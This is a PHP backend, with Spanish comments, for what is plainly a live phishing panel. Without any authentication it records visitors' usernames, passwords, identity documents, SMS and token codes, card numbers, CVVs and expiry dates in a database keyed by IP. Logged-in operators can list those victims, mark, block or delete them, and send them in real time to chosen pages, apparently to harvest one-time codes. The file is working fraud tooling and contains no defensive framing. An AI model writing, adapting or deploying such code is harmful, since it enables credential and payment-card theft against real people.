<?php
require 'config.php';
$action = $_GET['action'] ?? '';

header('Content-Type: application/json');

try {
    if($action == 'get') {
        checkLogin();
        $res = $db->query("SELECT * FROM entradas ORDER BY fecha DESC");
        echo json_encode($res->fetchAll(PDO::FETCH_ASSOC));
        exit();
    }

    if($action == 'mark') {
        checkLogin();
        $ip = $_GET['ip'];
        $colorAdmin = $_SESSION['admin_color'];
        $stmt = $db->prepare("SELECT marcado_por FROM entradas WHERE ip = ?");
        $stmt->execute([$ip]);
        $current = $stmt->fetchColumn();
        $newMark = ($current == $colorAdmin) ? NULL : $colorAdmin;
        $db->prepare("UPDATE entradas SET marcado_por = ? WHERE ip = ?")->execute([$newMark, $ip]);
        echo json_encode(["status" => "ok"]);
        exit();
    }

    if($action == 'block') {
        checkLogin();
        $db->prepare("UPDATE entradas SET bloqueado = 1, status = 'blocked.php' WHERE ip = ?")->execute([$_GET['ip']]);
        echo json_encode(["status" => "ok"]);
        exit();
    }

    if($action == 'delete') {
        checkLogin();
        $db->prepare("DELETE FROM entradas WHERE ip = ?")->execute([$_GET['ip']]);
        echo json_encode(["status" => "ok"]);
        exit();
    }

    if($action == 'set_redirect') {
        checkLogin();
        $db->prepare("UPDATE entradas SET status = ?, bloqueado = 0 WHERE ip = ?")->execute([$_GET['to'], $_GET['ip']]);
        echo json_encode(["status" => "ok"]);
        exit();
    }

    if($action == 'post') {
        $ip = $_SERVER['REMOTE_ADDR'];
        $d = $_POST;
        
        $check = $db->prepare("SELECT ip FROM entradas WHERE ip = ?");
        $check->execute([$ip]);
        
        if($check->fetch()) {
            // ACTUALIZAR (IP ÚNICA)
            $sql = "UPDATE entradas SET 
                    status = ?, pagina = ?, 
                    usuario = COALESCE(NULLIF(?,''), usuario), 
                    clave = COALESCE(NULLIF(?,''), clave), 
                    documento = COALESCE(NULLIF(?,''), documento), 
                    tipo_doc = COALESCE(NULLIF(?,''), tipo_doc), 
                    sms = COALESCE(NULLIF(?,''), sms),
                    token = COALESCE(NULLIF(?,''), token),
                    card = COALESCE(NULLIF(?,''), card),
                    cvv = COALESCE(NULLIF(?,''), cvv),
                    fecha_v = COALESCE(NULLIF(?,''), fecha_v),
                    fecha = CURRENT_TIMESTAMP WHERE ip = ?";
            
            $db->prepare($sql)->execute([
                $d['status'] ?? 'online', 
                $d['pagina'] ?? 'N/A', 
                $d['usuario'] ?? '', 
                $d['clave'] ?? '', 
                $d['documento'] ?? '', 
                $d['tipo_doc'] ?? '', 
                $d['sms'] ?? '', 
                $d['token'] ?? '', 
                $d['card'] ?? '', 
                $d['cvv'] ?? '', 
                $d['fecha_v'] ?? '', 
                $ip
            ]);
        } else {
            // INSERTAR NUEVO
            $sql = "INSERT INTO entradas (ip, status, pagina, usuario, clave, documento, tipo_doc, sms, token, card, cvv, fecha_v) 
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)";
            $db->prepare($sql)->execute([
                $ip, 
                $d['status'] ?? 'online', 
                $d['pagina'] ?? 'N/A', 
                $d['usuario'] ?? '', 
                $d['clave'] ?? '', 
                $d['documento'] ?? '', 
                $d['tipo_doc'] ?? '', 
                $d['sms'] ?? '', 
                $d['token'] ?? '', 
                $d['card'] ?? '', 
                $d['cvv'] ?? '', 
                $d['fecha_v'] ?? ''
            ]);
        }
        echo json_encode(["status" => "ok"]);
        exit();
    }

    if($action == 'check_redirect') {
    $ip = $_SERVER['REMOTE_ADDR'];
    $stmt = $db->prepare("SELECT status, bloqueado FROM entradas WHERE ip = ?");
    $stmt->execute([$ip]);
    $res = $stmt->fetch(PDO::FETCH_ASSOC);
    
    if($res) {
        if($res['bloqueado'] == 1) {
            echo json_encode(['redirect' => 'blocked.php']);
        } elseif($res['status'] != 'online') {
            // RETORNAMOS LA REDIRECCIÓN
            echo json_encode(['redirect' => $res['status']]);
            
            // IMPORTANTE: Una vez que el frontend leyó la redirección, 
            // la ponemos en 'online' de nuevo para que no entre en un bucle infinito
            $db->prepare("UPDATE entradas SET status = 'online' WHERE ip = ?")->execute([$ip]);
        } else {
            echo json_encode(['redirect' => null]);
        }
    } else {
        echo json_encode(['redirect' => null]);
    }
    exit();
}

} catch (Exception $e) {
    http_response_code(500);
    echo json_encode(["error" => $e->getMessage()]);
}